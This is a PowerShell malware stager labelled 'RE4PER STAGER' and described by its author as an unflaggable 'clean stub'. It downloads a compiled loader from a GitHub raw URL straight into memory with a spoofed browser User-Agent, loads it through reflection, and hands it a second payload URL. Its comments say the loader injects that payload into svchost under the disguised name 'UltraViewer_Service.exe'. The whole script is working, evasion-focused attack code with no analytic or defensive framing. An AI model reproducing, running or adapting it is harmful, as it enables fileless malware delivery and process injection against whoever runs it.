# ============================================================
# RE4PER STAGER — Clean Stub (Unflaggable)
# ============================================================

$LoaderUrl = "https://raw.githubusercontent.com/RE4PERxAlive/exet/refs/heads/main/UltraViewer_Service.exe"
$PayloadUrl = "https://raw.githubusercontent.com/RE4PERxAlive/exet/refs/heads/main/%7EWRL087ds.tmp"
$TempDir = $env:TEMP
$LoaderPath = Join-Path $TempDir "~WRL087ds_loader.tmp"

# 1. Download the compiled C# Loader into memory and execute it
# No files written to disk. It runs entirely in RAM.
$wc = New-Object System.Net.WebClient
$wc.Headers.Add("User-Agent", "Mozilla/5.0")
$loaderBytes = $wc.DownloadData($LoaderUrl)

# 2. Execute the Loader and pass it the Payload URL and Name
# The loader will download the .tmp, inject it into svchost, and spoof the name.
$assembly = [System.Reflection.Assembly]::Load($loaderBytes)
$entryPoint = $assembly.EntryPoint
$entryPoint.Invoke($null, @($null, [string[]]@($PayloadUrl, "UltraViewer_Service.exe")))

[System.Environment]::Exit(0)
